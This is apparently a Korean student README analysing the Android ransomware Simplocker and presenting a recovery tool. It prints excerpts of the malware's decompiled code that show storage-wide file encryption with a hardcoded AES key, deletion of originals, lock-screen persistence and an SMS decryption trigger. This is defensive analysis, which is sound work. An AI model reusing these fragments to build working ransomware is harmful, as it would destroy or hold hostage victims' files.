# Android 랜섬웨어(Simplocker) 정적 분석 및 복구 도구

보안응용 수업에서 받은 안드로이드 악성 APK를 정적 분석하고 여기서 찾은 암호화 방식으로 **피해 파일 복구 도구**까지 만들었습니다.

악성 APK 원본과 디컴파일한 전체 소스는 올리지 않았습니다. 판단 근거가 되는 코드만 발췌했고 샘플은 아래 SHA-256으로 확인할 수 있습니다.

## 분석 대상

| 항목 | 값 |
|---|---|
| 파일 | ransome.apk (29,904 bytes) |
| SHA-256 | `7f3b225ab7a1455a5128bf9db9f68ccdf8e20a2bb8611b9b709cddcf421b8739` |
| 패키지명 | `org.simplelocker` |
| VirusTotal | 65개 엔진 중 34개 탐지 · `trojan.simplocker/pletor` (랜섬웨어, 트로이 목마) |
| 대표 탐지명 | ESET `Android/Simplocker.B` 변형 · Kaspersky `HEUR:Trojan-Ransom.AndroidOS.Pletor.a` · AhnLab `Trojan/Android.Simplelock` |

![VirusTotal 결과](images/virustotal.png)

## 결론

사용자 외부 저장소의 사진·문서·영상 파일을 **AES로 암호화해 `.enc`로 바꾸고 원본을 삭제**하는 랜섬웨어입니다. 이 밖에 잠금 화면을 1초마다 다시 띄우고 부팅하면 자동으로 다시 실행됩니다. 특정 SMS를 받으면 복호화가 시작되고 단말 ID를 외부 서버로 보내는 코드도 들어 있습니다.

다만 **키 재료와 IV가 코드에 하드코딩**되어 있어 피해자별 키가 없습니다. 그래서 정적 분석만으로 복호화 방법을 알아낼 수 있었고 이를 바탕으로 [`decryptor/decrypt.py`](decryptor/decrypt.py)를 만들었습니다.

## 분석 방법

| 단계 | 도구 | 목적 |
|---|---|---|
| 1 | APKTool | AndroidManifest.xml·리소스 디코딩 (권한, 컴포넌트) |
| 2 | dex2jar | classes.dex → JAR 변환 |
| 3 | JD-GUI | Java 코드 수준으로 동작 확인 |
| 4 | 매핑 | Manifest 권한 ↔ 실제 코드 동작 연결 |
| 5 | VirusTotal | SHA-256으로 교차 검증 |

재현 명령 (Windows PowerShell, 샘플은 격리된 폴더에 둘 것)

```powershell
# 1) APKTool: Manifest·리소스 디코딩
java -jar apktool_3.0.2.jar d .\sample\ransome.apk -o .\result

# 2) dex2jar: classes.dex → JAR
.\dex-tools-v2.4\d2j-dex2jar.bat .\sample\ransome.apk -o .\result\ransome-dex2jar.jar

# 3) JD-GUI로 JAR 열기
.\jd-gui-windows-1.6.6\jd-gui.exe .\result\ransome-dex2jar.jar

# 4) 샘플 해시 (VirusTotal 조회용)
Get-FileHash .\sample\ransome.apk -Algorithm SHA256
```

APKTool 디코딩 결과

![APKTool 결과 폴더](images/01_apktool_result.png)

AndroidManifest.xml (APKTool 디코딩 결과)

```xml
<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android" android:installLocation="auto" package="org.simplelocker">
    <uses-permission android:name="android.permission.INTERNET"/>
    <uses-permission android:name="android.permission.ACCESS_NETWORK_STATE"/>
    <uses-permission android:name="android.permission.READ_PHONE_STATE"/>
    <uses-permission android:name="android.permission.RECEIVE_BOOT_COMPLETED"/>
    <uses-permission android:name="android.permission.WAKE_LOCK"/>
    <uses-permission android:name="android.permission.RECEIVE_SMS"/>
    <uses-permission android:name="android.permission.WRITE_EXTERNAL_STORAGE"/>
    <uses-permission android:name="android.permission.READ_EXTERNAL_STORAGE"/>
    <application android:allowBackup="false" android:label="@string/app_name">
        <activity android:launchMode="singleTop" android:name=".Main" android:theme="@style/AppTheme">
            <intent-filter>
                <action android:name="android.intent.action.MAIN"/>
                <category android:name="android.intent.category.LAUNCHER"/>
            </intent-filter>
        </activity>
        <receiver android:enabled="true" android:exported="true" android:name=".ServiceStarter">
            <intent-filter>
                <action android:name="android.intent.action.BOOT_COMPLETED"/>
            </intent-filter>
        </receiver>
        <receiver android:enabled="true" android:exported="true" android:name=".SDCardServiceStarter">
            <intent-filter>
                <action android:name="android.intent.action.ACTION_EXTERNAL_APPLICATIONS_AVAILABLE"/>
            </intent-filter>
        </receiver>
        <receiver android:enabled="true" android:exported="true" android:name=".MessageReceiver">
            <intent-filter android:priority="999">
                <action android:name="android.provider.Telephony.SMS_RECEIVED"/>
            </intent-filter>
        </receiver>
        <service android:name=".MainService"/>
        <service android:name=".DecryptService"/>
    </application>
</manifest>
```

JD-GUI에서 연 클래스 구조

![JD-GUI 트리](images/03_jdgui_tree.png)

## 실행 흐름

`MainService.onCreate()` — 모든 악성 동작의 시작점 (JD-GUI 디컴파일 결과)

```java
public void onCreate() {
  this.c = ((PowerManager)getSystemService("power")).newWakeLock(1, "WakeLock");
  this.c.acquire();                                       // 절전 진입 방지
  ...
  ScheduledExecutorService ses = Executors.newSingleThreadScheduledExecutor();
  ses.scheduleAtFixedRate(new g(this), 0L, 180L, TimeUnit.SECONDS);  // 180초마다 서버 통신
  ses.scheduleAtFixedRate(new h(this), 1L, 1L, TimeUnit.SECONDS);    // 1초마다 잠금 화면 재실행
  (new Thread(new i(this))).start();                                  // 파일 암호화 스레드
}
```

```
앱 실행 / 부팅 완료 / 외부 저장소 이벤트
  → MainService 시작 → WakeLock 획득
      ├─ i (Thread)       : 외부 저장소 파일 암호화 + 원본 삭제
      ├─ h (1초마다)       : Main Activity 재실행 → 잠금 화면 유지
      └─ g (180초마다)     : 단말 ID 포함 JSON을 외부 서버로 전송
SMS 본문에 "stopec" 포함 → DecryptService → .enc 파일 복호화
```

## 권한과 실제 동작

| Permission | 코드상 동작 |
|---|---|
| READ/WRITE_EXTERNAL_STORAGE | 외부 저장소 재귀 탐색, `.enc` 생성, 원본 삭제 |
| WAKE_LOCK | 암호화 중 절전 진입 방지 |
| RECEIVE_BOOT_COMPLETED | 부팅 후 `MainService` 재시작 (지속성) |
| RECEIVE_SMS | SMS 본문에서 `stopec` 검사 → 복호화 서비스 실행 |
| INTERNET, READ_PHONE_STATE | `getDeviceId()`로 단말 ID 수집 후 외부 URL로 전송 |

## 핵심 근거 코드 (발췌)

**암호화 대상 확장자** — `b.java`
```java
Arrays.asList("jpeg","jpg","png","bmp","gif","pdf","doc","docx","txt","avi","mkv","3gp","mp4");
```

**키 생성과 암호화 방식** — `a.java` 생성자

```java
public a(String paramString) {
  MessageDigest messageDigest = MessageDigest.getInstance("SHA-256");
  messageDigest.update(paramString.getBytes("UTF-8"));               // 키 재료 → SHA-256
  byte[] arrayOfByte = new byte[32];
  System.arraycopy(messageDigest.digest(), 0, arrayOfByte, 0, arrayOfByte.length);
  this.a = Cipher.getInstance("AES/CBC/PKCS7Padding");
  this.b = new SecretKeySpec(arrayOfByte, "AES");                    // 256비트 AES 키
  this.c = new IvParameterSpec(new byte[16]);                        // IV 0으로 고정
}
```

**외부 저장소 탐색** — `d.java` 생성자

```java
public d(Context paramContext) {
  this.d = paramContext.getSharedPreferences("AppPrefs", 0);
  a(new File(Environment.getExternalStorageDirectory().toString()));  // 외부 저장소 전체 재귀 탐색
}
```

**암호화 후 원본 삭제** — `d.a()`

```java
public final void a() {
  if (!this.d.getBoolean("FILES_WAS_ENCRYPTED", false) && c()) {
    a a = new a("jndlasf074hr");                                      // 하드코딩된 키 재료
    Iterator<String> iterator = this.a.iterator();
    while (true) {
      if (!iterator.hasNext()) {
        j.a(this.d, "FILES_WAS_ENCRYPTED");
        return;
      }
      String str = iterator.next();
      a.a(str, String.valueOf(str) + ".enc");                         // 원본 → 원본.enc
      (new File(str)).delete();                                       // 원본 삭제
    }
  }
}
```

**잠금 화면 유지** — `h.java` (1초마다 실행)
```java
if (!prefs.getBoolean("DISABLE_LOCKER", false) && !Main.a) {
    startActivity(new Intent(this, Main.class));           // FLAG_ACTIVITY_NEW_TASK
}
```

**SMS 복호화 트리거** — `MessageReceiver.onReceive()` (JD-GUI가 Java로 복원하지 못해 바이트코드로 출력, 발췌)

```
//  22: ldc 'pdus'
// 114: invokestatic createFromPdu : ([B)Landroid/telephony/SmsMessage;
// 193: invokevirtual getMessageBody : ()Ljava/lang/String;
// 230: ldc 'stopec'
// 232: invokevirtual indexOf : (Ljava/lang/String;)I
// 236: if_icmpeq -> 93                      // "stopec"이 없으면 무시
// 239: getstatic org/simplelocker/DecryptService.a : Z
// 256: invokevirtual startService           // 있으면 DecryptService 실행
```

## 악성 행위 판단

| 행위 | 근거 | 판단 |
|---|---|---|
| 파일 탐색 | `getExternalStorageDirectory()` 재귀 탐색 | 사용자 파일 수집 |
| 표적 선별 | 사진·문서·영상 확장자 목록 | 개인 중요 파일 표적 |
| 암호화 + 원본 삭제 | AES/CBC 암호화 후 `delete()` | **랜섬웨어 핵심 행위** |
| 잠금 화면 유지 | 1초 주기 Activity 재실행, `onKeyDown` 무력화 | 정상 사용 방해 |
| 지속성 | `BOOT_COMPLETED`, 외부 저장소 이벤트 수신 | 재부팅 후 재실행 |
| 원격 제어 | SMS `stopec` 수신 시 복호화 | 공격자 명령으로 복구 |
| 정보 전송 | 단말 ID JSON → 외부 URL | 감염 단말 식별 |

## 복구 도구

```bash
pip install -r decryptor/requirements.txt
python decryptor/decrypt.py <.enc 파일 또는 폴더>              # .enc는 남겨 둠
python decryptor/decrypt.py <폴더> --remove-enc                # 복구 후 .enc 삭제
python decryptor/decrypt.py <폴더> --dry-run                   # 쓰지 않고 시험
```

- 키: `SHA-256("jndlasf074hr")`, IV: 16바이트 0, AES/CBC/PKCS7
- 같은 이름의 파일이 이미 있으면 덮어쓰지 않고 건너뜁니다.
- 테스트(`python -m pytest tests/`)는 실제 샘플을 실행하지 않습니다. 같은 방식으로 직접 암호화한 테스트 파일이 원본과 똑같이 복구되는지 확인합니다.

## 한계와 추가 분석 방안

- 정적 분석만 수행했습니다. 실제 화면 문구, 서버 응답, 네트워크 패킷은 확인하지 않았습니다.
- VirusTotal 기준 C2 도메인은 현재 존재하지 않습니다(`nxdomain`).
- 동적 분석을 한다면 격리된 에뮬레이터에서 `.enc` 변환, `stopec` SMS 반응, 전송 패킷을 확인할 수 있습니다. 개인 파일이 있는 실제 기기에서는 실행하면 안 됩니다.

## 파일 구성

```
README.md              이 문서 (분석 요약)
ioc.md                 침해 지표 (해시, 도메인, 문자열)
decryptor/decrypt.py   .enc 파일 복구 도구
tests/test_decrypt.py  복구 도구 테스트
images/                VirusTotal·APKTool·JD-GUI 캡처
```

---
작성: 최형찬 (강남대학교 소프트웨어전공) · 보안응용 수업 과제 기반
